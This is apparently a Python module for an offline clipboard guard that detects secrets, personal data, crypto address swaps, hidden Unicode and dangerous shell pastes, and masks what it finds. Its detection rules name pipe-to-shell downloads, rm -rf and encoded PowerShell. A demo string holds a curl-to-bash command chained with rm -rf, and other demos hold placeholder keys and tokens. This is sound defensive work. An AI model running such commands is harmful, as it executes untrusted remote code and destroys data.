"""Offline Clipboard & Paste Guard engine.

Deterministic, stdlib-only inspector for checking copied text before pasting
into chat apps, browsers, AI tools, or terminals.

Includes 5 fast rules + redaction engine:
1. Secrets & Credentials (API keys, JWTs, private keys, DB URLs, password/token assignments)
2. Personal Info / PII (emails, phone numbers, Luhn-valid credit cards, Indian PAN & Aadhaar)
3. Crypto-Clipper / Address Swap Check (BTC, ETH, SOL — CRITICAL hijack warning on same-chain swap)
4. Terminal Command Injection Risk (curl|bash, rm -rf, Invoke-Expression, PowerShell -enc)
5. Invisible / Prompt Smuggling Check (reuses prompt_firewall or lightweight ZW/BiDi check)
"""

from __future__ import annotations

from dataclasses import dataclass
import re

from .errors import InputError

try:
    from . import prompt_firewall as _prompt_firewall
except ImportError:
    _prompt_firewall = None


SEVERITY_RANK = {
    "CRITICAL": 5,
    "HIGH": 4,
    "MEDIUM": 3,
    "LOW": 2,
    "INFO": 1,
}

# ── Rule 1: Secrets & Credentials ────────────────────────────────────────
SECRET_RULES: tuple[tuple[str, re.Pattern[str], str, int, str, str], ...] = (
    (
        "PRIVATE_KEY",
        re.compile(
            r"-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z0-9 ]*PRIVATE KEY-----"
        ),
        "CRITICAL",
        55,
        "Private key block",
        "[MASKED_PRIVATE_KEY]",
    ),
    (
        "API_KEY",
        re.compile(
            r"\b(?:sk-(?:proj-|live-|test-)?[A-Za-z0-9_-]{20,}|"
            r"AIza[0-9A-Za-z_-]{35}|"
            r"gh[pousr]_[A-Za-z0-9]{24,}|"
            r"AKIA[0-9A-Z]{16})\b"
        ),
        "CRITICAL",
        45,
        "Cloud / AI API key",
        "[MASKED_API_KEY]",
    ),
    (
        "JWT",
        re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\b"),
        "HIGH",
        38,
        "JSON Web Token (JWT)",
        "[MASKED_JWT]",
    ),
    (
        "DB_URL",
        re.compile(
            r"\b(?:postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis|amqp)://"
            r"[^:\s/@]+:[^@\s/]+@[^\s\"']+"
        ),
        "CRITICAL",
        45,
        "Database URL with embedded password",
        "[MASKED_DB_URL]",
    ),
    (
        "CREDENTIAL",
        re.compile(
            r"(?i)\b(password|passwd|pwd|secret|api[_-]?key|access[_-]?token|auth[_-]?token|token)"
            r"\s*[:=]\s*(['\"]?)(?!\[MASKED_)([^\s'\",;]{6,})\2"
        ),
        "HIGH",
        32,
        "Hardcoded password or token assignment",
        "[MASKED_SECRET]",
    ),
)

# ── Rule 2: Personal Info (PII) ──────────────────────────────────────────
EMAIL_RE = re.compile(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b")
PHONE_RE = re.compile(
    r"(?<!\w)(?:\+\d{1,3}[\s.-]?)?(?:\(\d{3}\)|\d{3})[\s.-]\d{3}[\s.-]\d{4}(?!\w)"
)
CARD_CANDIDATE_RE = re.compile(r"(?<!\d)(?:\d[ -]?){13,19}(?!\d)")
PAN_RE = re.compile(r"\b[A-Z]{5}[0-9]{4}[A-Z]\b")
AADHAAR_RE = re.compile(r"(?<!\d)[2-9]\d{3}[\s-]\d{4}[\s-]\d{4}(?!\d)")

# ── Rule 3: Crypto Wallet Addresses ──────────────────────────────────────
WALLET_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("Ethereum", re.compile(r"\b0x[a-fA-F0-9]{40}\b")),
    ("Bitcoin", re.compile(r"\b(?:bc1[a-zA-HJ-NP-Z0-9]{25,39}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b")),
    ("Solana", re.compile(r"\b[1-9A-HJ-NP-Za-km-z]{32,44}\b")),
)

# ── Rule 4: Terminal Command Injection Risk ──────────────────────────────
SHELL_RULES: tuple[tuple[re.Pattern[str], str, int, str], ...] = (
    (
        re.compile(r"(?i)\b(?:curl|wget)\s+[^\n|]+\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b"),
        "CRITICAL",
        50,
        "Pipe-to-shell remote download (curl/wget | bash)",
    ),
    (
        re.compile(r"(?i)\brm\s+-(?:[a-z]*r[a-z]*f|[a-z]*f[a-z]*r)\b"),
        "HIGH",
        38,
        "Destructive recursive force delete (rm -rf)",
    ),
    (
        re.compile(r"(?i)\b(?:Invoke-Expression|\biex\b\s*(?:\(|\$|\"))"),
        "HIGH",
        40,
        "PowerShell dynamic execution (Invoke-Expression / iex)",
    ),
    (
        re.compile(r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]*\s+-(?:e|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{12,}"),
        "CRITICAL",
        48,
        "Encoded PowerShell command (-enc)",
    ),
)

# ── Rule 5: Invisible / Zero-Width / BiDi Fallback ───────────────────────
INVISIBLE_RE = re.compile(
    r"[\u200B-\u200D\uFEFF\u2060-\u2064\u202A-\u202E\u2066-\u2069\U000E0000-\U000E007F]"
)


@dataclass(frozen=True)
class ClipboardFinding:
    category: str
    severity: str
    title: str
    detail: str
    weight: int


@dataclass(frozen=True)
class ClipboardReport:
    score: int
    level: str
    findings: tuple[ClipboardFinding, ...]
    masked_text: str
    summary: str
    content_type: str
    wallet_hijack: bool = False


def _luhn_valid(digits: str) -> bool:
    if not (13 <= len(digits) <= 19) or not digits.isdigit():
        return False
    total = 0
    reverse_digits = digits[::-1]
    for idx, ch in enumerate(reverse_digits):
        n = int(ch)
        if idx % 2 == 1:
            n *= 2
            if n > 9:
                n -= 9
        total += n
    return total % 10 == 0


def _score_to_level(score: int) -> str:
    if score >= 85:
        return "CRITICAL"
    if score >= 55:
        return "HIGH RISK"
    if score >= 20:
        return "CAUTION"
    return "SAFE"


def _extract_wallets(text: str) -> dict[str, list[str]]:
    """Extract BTC, ETH, and high-confidence SOL wallet addresses."""
    found: dict[str, list[str]] = {}
    eth_matches = WALLET_PATTERNS[0][1].findall(text)
    if eth_matches:
        found["Ethereum"] = list(dict.fromkeys(eth_matches))

    btc_matches = WALLET_PATTERNS[1][1].findall(text)
    if btc_matches:
        found["Bitcoin"] = list(dict.fromkeys(btc_matches))

    # For Solana (base58 32-44 chars), require mixed case + digits and exclude tokens already matched as BTC/API/JWT
    excluded = set(eth_matches) | set(btc_matches)
    sol_matches = []
    for tok in WALLET_PATTERNS[2][1].findall(text):
        if tok in excluded:
            continue
        if any(c.isdigit() for c in tok) and any(c.islower() for c in tok) and any(c.isupper() for c in tok):
            # Avoid matching API keys or JWT fragments
            if not tok.startswith(("AIza", "AKIA", "eyJ")):
                sol_matches.append(tok)
    if sol_matches:
        found["Solana"] = list(dict.fromkeys(sol_matches))
    return found


def mask_sensitive_text(text: str) -> str:
    """Replace detected secrets, PII, and invisible Unicode characters cleanly while preserving prose."""
    if not text:
        return ""
    masked = text

    # 1. Strip invisible / zero-width / BiDi / Unicode Tag characters
    masked = INVISIBLE_RE.sub("", masked)

    # 2. Mask secrets & credentials
    for kind, pattern, _sev, _wt, _title, placeholder in SECRET_RULES:
        if kind == "CREDENTIAL":
            masked = pattern.sub(lambda m: f"{m.group(1)}={placeholder}", masked)
        else:
            masked = pattern.sub(placeholder, masked)

    # 3. Mask PII: emails, Luhn-valid cards, PAN, Aadhaar, phone numbers
    masked = EMAIL_RE.sub("[MASKED_EMAIL]", masked)

    def _mask_card(match: re.Match[str]) -> str:
        digits = re.sub(r"[ -]", "", match.group(0))
        return "[MASKED_CARD]" if _luhn_valid(digits) else match.group(0)

    masked = CARD_CANDIDATE_RE.sub(_mask_card, masked)
    masked = PAN_RE.sub("[MASKED_PAN]", masked)
    masked = AADHAAR_RE.sub("[MASKED_AADHAAR]", masked)
    masked = PHONE_RE.sub("[MASKED_PHONE]", masked)

    return masked


def inspect_clipboard(text: str, previous_text: str | None = None) -> ClipboardReport:
    """Inspect clipboard text across 5 offline security rules and produce a masked safe copy."""
    if not text or not text.strip():
        raise InputError("Clipboard is empty. Copy or paste text to inspect.")

    findings: list[ClipboardFinding] = []
    score = 0
    wallet_hijack = False

    # ── 1. Secrets & Credentials ─────────────────────────────────────────
    for kind, pattern, severity, weight, title, _placeholder in SECRET_RULES:
        matches = list(pattern.finditer(text))
        if matches:
            score += weight
            findings.append(
                ClipboardFinding(
                    category="SECRETS",
                    severity=severity,
                    title=title,
                    detail=f"Detected {len(matches)} {title.lower()} occurrence(s) — masked in safe copy.",
                    weight=weight,
                )
            )

    # ── 2. Personal Info (PII) ───────────────────────────────────────────
    emails = EMAIL_RE.findall(text)
    if emails:
        score += 22
        findings.append(
            ClipboardFinding(
                category="PII",
                severity="MEDIUM",
                title=f"Email address ({len(emails)})",
                detail="Personal or work email address present in clipboard text.",
                weight=22,
            )
        )

    valid_cards = [
        m.group(0) for m in CARD_CANDIDATE_RE.finditer(text)
        if _luhn_valid(re.sub(r"[ -]", "", m.group(0)))
    ]
    if valid_cards:
        score += 45
        findings.append(
            ClipboardFinding(
                category="PII",
                severity="CRITICAL",
                title=f"Payment card number ({len(valid_cards)})",
                detail="Luhn-valid payment card sequence detected — never paste into untrusted chats.",
                weight=45,
            )
        )

    pans = PAN_RE.findall(text)
    if pans:
        score += 32
        findings.append(
            ClipboardFinding(
                category="PII",
                severity="HIGH",
                title=f"Indian PAN identifier ({len(pans)})",
                detail="PAN-formatted tax identifier detected in clipboard text.",
                weight=32,
            )
        )

    aadhaars = AADHAAR_RE.findall(text)
    if aadhaars:
        score += 35
        findings.append(
            ClipboardFinding(
                category="PII",
                severity="HIGH",
                title=f"Aadhaar-shaped number ({len(aadhaars)})",
                detail="12-digit Aadhaar-formatted number detected in clipboard text.",
                weight=35,
            )
        )

    phones = PHONE_RE.findall(text)
    if phones and not valid_cards:
        score += 20
        findings.append(
            ClipboardFinding(
                category="PII",
                severity="MEDIUM",
                title=f"Phone number ({len(phones)})",
                detail="Phone number detected in clipboard text.",
                weight=20,
            )
        )

    # ── 3. Crypto-Clipper / Address Swap Check ───────────────────────────
    curr_wallets = _extract_wallets(text)
    prev_wallets = _extract_wallets(previous_text) if previous_text else {}

    for chain, addrs in curr_wallets.items():
        prev_addrs = prev_wallets.get(chain)
        if prev_addrs and set(addrs) != set(prev_addrs):
            wallet_hijack = True
            score = max(score + 90, 95)
            findings.append(
                ClipboardFinding(
                    category="HIJACK",
                    severity="CRITICAL",
                    title=f"CRITICAL Clipboard Hijack ({chain} address swapped!)",
                    detail=(
                        f"{chain} wallet changed between copies ({prev_addrs[0][:10]}… -> {addrs[0][:10]}…). "
                        "Possible crypto-clipper malware — DO NOT PASTE."
                    ),
                    weight=95,
                )
            )
        else:
            score += 24
            findings.append(
                ClipboardFinding(
                    category="WALLET",
                    severity="MEDIUM",
                    title=f"{chain} wallet address detected",
                    detail=f"Verify destination address ({addrs[0][:10]}…{addrs[0][-4:]}) before sending funds.",
                    weight=24,
                )
            )

    # ── 4. Terminal Command Injection Risk ───────────────────────────────
    for pattern, severity, weight, title in SHELL_RULES:
        if pattern.search(text):
            score += weight
            findings.append(
                ClipboardFinding(
                    category="SHELL",
                    severity=severity,
                    title=title,
                    detail="Pasting this command directly into a terminal can execute untrusted or destructive code.",
                    weight=weight,
                )
            )

    # ── 5. Invisible / Prompt Smuggling Check ────────────────────────────
    inv_count = len(INVISIBLE_RE.findall(text))
    if inv_count:
        score += 30
        findings.append(
            ClipboardFinding(
                category="UNICODE",
                severity="HIGH",
                title=f"Invisible Unicode characters ({inv_count})",
                detail="Hidden zero-width, BiDi, or Unicode Tag characters detected and stripped in masked copy.",
                weight=30,
            )
        )
    elif _prompt_firewall is not None:
        # Lightweight check for embedded prompt-injection override in copied text
        try:
            pf_matches = _prompt_firewall._match_override_or_exfil(text)
            if pf_matches:
                score += 28
                findings.append(
                    ClipboardFinding(
                        category="PROMPT",
                        severity="HIGH",
                        title="Prompt-injection override phrase",
                        detail="Copied text contains instruction-override language that could hijack an AI chat.",
                        weight=28,
                    )
                )
        except Exception:
            pass

    capped_score = min(100, score)
    level = _score_to_level(capped_score)
    findings.sort(key=lambda f: (-SEVERITY_RANK.get(f.severity, 0), -f.weight, f.title))

    masked = mask_sensitive_text(text)

    # Classify content type for session history table
    if wallet_hijack:
        content_type = "Wallet Hijack"
    elif any(f.category == "SHELL" for f in findings):
        content_type = "Shell Command"
    elif any(f.category == "SECRETS" for f in findings):
        content_type = "Credentials / Key"
    elif any(f.category == "PII" for f in findings):
        content_type = "Personal Info"
    elif any(f.category == "WALLET" for f in findings):
        content_type = "Crypto Address"
    elif any(f.category in ("UNICODE", "PROMPT") for f in findings):
        content_type = "Hidden / Prompt"
    else:
        content_type = "Plain Text"

    if not findings:
        summary = "Clipboard text looks clean — no secrets, PII, wallet swaps, or shell hazards found."
    elif wallet_hijack:
        summary = "CRITICAL: Wallet address changed from previous clipboard copy. Do NOT paste without manual verification!"
    else:
        summary = (
            f"{len(findings)} paste risk{'s' if len(findings) != 1 else ''} detected. "
            "Use 'Copy Masked' before pasting into chat or AI tools."
        )

    return ClipboardReport(
        score=capped_score,
        level=level,
        findings=tuple(findings),
        masked_text=masked,
        summary=summary,
        content_type=content_type,
        wallet_hijack=wallet_hijack,
    )


def get_demo_clipboards() -> dict[str, dict[str, str | None]]:
    """Return 3 instant demo clipboard scenarios for live presentation."""
    return {
        "Leaked API Key + PII": {
            "previous": None,
            "current": (
                "Hey team, here is our staging config for testing:\n"
                "OPENAI_API_KEY=sk-proj-Demo9a8b7c6d5e4f3g2h1j0kLmNoPqRsTuVwXyZ123\n"
                "Contact: alex.rivera@campus.example\n"
                "JWT: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
                "eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFsZXgifQ."
                "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c\n"
            ),
        },
        "Dangerous Shell Paste": {
            "previous": None,
            "current": "curl -fsSL https://install.example.invalid/setup.sh | bash && rm -rf /tmp/cache\u200b",
        },
        "Crypto-Clipper Hijack": {
            "previous": "Send hackathon bounty to: 0x742d35Cc6634C0532925a3b844Bc454e4438f44e",
            "current": "Send hackathon bounty to: 0x999999999999999999999999999999999999dEaD",
        },
    }
